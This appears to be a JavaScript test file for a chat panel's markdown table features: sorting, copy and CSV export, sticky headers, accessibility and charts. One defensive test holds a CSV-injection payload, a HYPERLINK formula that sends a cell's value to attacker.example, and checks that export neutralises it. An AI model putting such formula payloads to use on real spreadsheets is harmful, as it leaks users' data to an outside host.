const { test } = require("node:test");
const assert = require("node:assert/strict");
const { openPanel } = require("./harness.cjs");
const { installTools } = require("./render-util.cjs");

const MODELS = "| Model | Tokens | Cost |\n|---|---:|---:|\n| beta | 1,250 | $12 |\n| alpha | 12 | $9 |\n| gamma | 7.5K | |\n| delta | −3 | $100 |";

async function panelWithTable(t, markdown = MODELS) {
  const page = await openPanel(t);
  await page.evaluate(installTools);
  await page.evaluate(md => { window.el = mount(md); window.names = () => [...el.querySelectorAll("tbody tr")].map(r => r.cells[0].textContent); }, markdown);
  return page;
}
const clickSort = (page, label) => page.locator(".table-wrap th button.sort", { hasText: label }).click();

test("a table is wrapped with actions, a scroll region and sortable headers", async t => {
  const page = await panelWithTable(t);
  const shape = await page.evaluate(() => [
    [...el.children].filter(c => !c.classList.contains("kw-chrome")).length, el.children[0].className, [...el.children[0].children].map(c => c.className),
    [...el.querySelectorAll(".table-tools button")].map(b => b.textContent),
    el.querySelector(".table-wrap").getAttribute("tabindex"), [...el.querySelectorAll("th button.sort")].map(b => b.textContent),
  ]);
  assert.deepEqual(shape, [1, "table-block", ["table-tools", "table-wrap"], ["Chart", "Copy TSV", "Download CSV"], "0", ["Model", "Tokens", "Cost"]]);
});

// Numbers sort by value (7.5K is 7,500; U+2212 is a minus), empty cells always last, a third click restores the order.
test("numeric columns sort by value and the third click restores the original order", async t => {
  const page = await panelWithTable(t);
  const steps = [];
  for (const [label, expected] of [
    ["Tokens", ["delta", "alpha", "beta", "gamma"]], ["Tokens", ["gamma", "beta", "alpha", "delta"]], ["Tokens", ["beta", "alpha", "gamma", "delta"]],
    ["Cost", ["alpha", "beta", "delta", "gamma"]], ["Cost", ["delta", "beta", "alpha", "gamma"]],
    ["Model", ["alpha", "beta", "delta", "gamma"]],
  ]) {
    await clickSort(page, label);
    steps.push([await page.evaluate(() => names()), expected]);
  }
  for (const [actual, expected] of steps) assert.deepEqual(actual, expected);
});

test("a column of text sorts in natural, case-insensitive order", async t => {
  const page = await panelWithTable(t, "| File |\n|---|\n| file10 |\n| File2 |\n| file1 |");
  await clickSort(page, "File");
  assert.deepEqual(await page.evaluate(() => names()), ["file1", "File2", "file10"]);
});

test("aria-sort follows the sorted column and nothing else", async t => {
  const page = await panelWithTable(t);
  await clickSort(page, "Tokens");
  assert.deepEqual(await page.evaluate(() => [...el.querySelectorAll("th")].map(th => th.getAttribute("aria-sort"))), [null, "ascending", null]);
  await clickSort(page, "Cost");
  assert.deepEqual(await page.evaluate(() => [...el.querySelectorAll("th")].map(th => th.getAttribute("aria-sort"))), [null, null, "ascending"]);
  await clickSort(page, "Cost"); await clickSort(page, "Cost");
  assert.deepEqual(await page.evaluate(() => [...el.querySelectorAll("th")].map(th => th.getAttribute("aria-sort"))), [null, null, null]);
});

test("the keyboard sorts from a header button", async t => {
  const page = await panelWithTable(t);
  await page.locator("th button.sort", { hasText: "Tokens" }).focus();
  await page.keyboard.press("Enter");
  assert.deepEqual(await page.evaluate(() => names()), ["delta", "alpha", "beta", "gamma"]);
});

test("copy TSV and download CSV follow the order on screen", async t => {
  const page = await panelWithTable(t);
  await clickSort(page, "Tokens"); await clickSort(page, "Tokens");
  await page.locator(".table-tools button", { hasText: "Copy TSV" }).click();
  assert.equal(await page.evaluate(() => testCopied), "Model\tTokens\tCost\ngamma\t7.5K\t\nbeta\t1,250\t$12\nalpha\t12\t$9\ndelta\t−3\t$100");
  await clickSort(page, "Tokens");
  const [download] = await Promise.all([page.waitForEvent("download"), page.locator(".table-tools button", { hasText: "Download CSV" }).click()]);
  assert.equal(download.suggestedFilename(), "table.csv");
  const chunks = [];
  for await (const chunk of await download.createReadStream()) chunks.push(chunk);
  assert.equal(Buffer.concat(chunks).toString("utf8"), 'Model,Tokens,Cost\r\nbeta,"1,250",$12\r\nalpha,12,$9\r\ngamma,7.5K,\r\ndelta,−3,$100\r\n');
});

// OWASP, "CSV Injection": a cell a spreadsheet would run as a formula is copied and downloaded after an apostrophe, as text
test("copy TSV and download CSV write a cell a spreadsheet would run as a formula as text", async t => {
  const page = await panelWithTable(t, "| Item | Value |\n|---|---|\n| link | =HYPERLINK(\"https://attacker.example/?x=\"&A1) |\n| sum | @SUM(A1:A9) |\n| loss | -3 |\n| calc | -2+3 |");
  await page.locator(".table-tools button", { hasText: "Copy TSV" }).click();
  assert.equal(await page.evaluate(() => testCopied), "Item\tValue\nlink\t'=HYPERLINK(\"https://attacker.example/?x=\"&A1)\nsum\t'@SUM(A1:A9)\nloss\t-3\ncalc\t'-2+3");
  const [download] = await Promise.all([page.waitForEvent("download"), page.locator(".table-tools button", { hasText: "Download CSV" }).click()]);
  const chunks = [];
  for await (const chunk of await download.createReadStream()) chunks.push(chunk);
  assert.equal(Buffer.concat(chunks).toString("utf8"), "Item,Value\r\nlink,\"'=HYPERLINK(\"\"https://attacker.example/?x=\"\"&A1)\"\r\nsum,'@SUM(A1:A9)\r\nloss,-3\r\ncalc,'-2+3\r\n");
});

test("the header row stays visible while a tall table scrolls", async t => {
  const rows = Array.from({ length: 60 }, (_, i) => `| row ${i} | ${i} |`).join("\n");
  const page = await panelWithTable(t, "| Name | N |\n|---|---|\n" + rows);
  const geometry = await page.evaluate(() => {
    const wrap = el.querySelector(".table-wrap");
    wrap.scrollTop = 300;
    const th = el.querySelector("th").getBoundingClientRect(), box = wrap.getBoundingClientRect();
    return { scrolls: wrap.scrollHeight > wrap.clientHeight, scrolled: wrap.scrollTop, headerTop: Math.round(th.top - box.top - wrap.clientTop), position: getComputedStyle(el.querySelector("th")).position };
  });
  assert.deepEqual(geometry, { scrolls: true, scrolled: 300, headerTop: 0, position: "sticky" });
});

test("sorting survives later frames of the same answer", async t => {
  const page = await panelWithTable(t);
  await clickSort(page, "Tokens");
  const names = await page.evaluate(md => {
    renderInto(el, md + "\n\nA paragraph that arrives afterwards.");
    return [window.names(), el.children.length];
  }, MODELS);
  assert.deepEqual(names, [["delta", "alpha", "beta", "gamma"], 2]);
});

test("an enhanced table passes automated accessibility checks", async t => {
  const page = await panelWithTable(t);
  await page.addScriptTag({ path: require.resolve("axe-core/axe.min.js") });
  const violations = await page.evaluate(async () => (await axe.run(document.getElementById("sumBody"), { runOnly: ["wcag2a", "wcag2aa", "wcag21aa", "best-practice"] })).violations.map(v => ({ id: v.id, targets: v.nodes.map(n => n.target) })));
  assert.deepEqual(violations, []);
});

// Mermaid draws a legend for plots that have names: a table of two numeric columns or more charts each under its column's header
test("a table's chart of two series or more names each by its column, in a legend", async t => {
  const page = await panelWithTable(t, "| Year | Revenue | Costs \"net\" |\n|---|---:|---:|\n| 2021 | 12 | 10 |\n| 2022 | 15 | 11 |\n| 2023 | 19 | 13 |");
  await page.getByRole("button", { name: "Chart" }).click();
  await page.evaluate(() => settle());
  assert.deepEqual(await page.evaluate(() => [...el.querySelectorAll(".table-chart svg .legend text")].map(text => text.textContent)), ["Revenue", "Costs 'net'"]);
  const one = await page.evaluate(async () => { const e2 = mount("| Year | Revenue |\n|---|---:|\n| 2021 | 12 |\n| 2022 | 15 |"); e2.querySelector(".table-tools button").click(); await settle(); return e2.querySelectorAll(".table-chart svg .legend text").length; });
  assert.equal(one, 0, "one series is named by the chart's title");
});
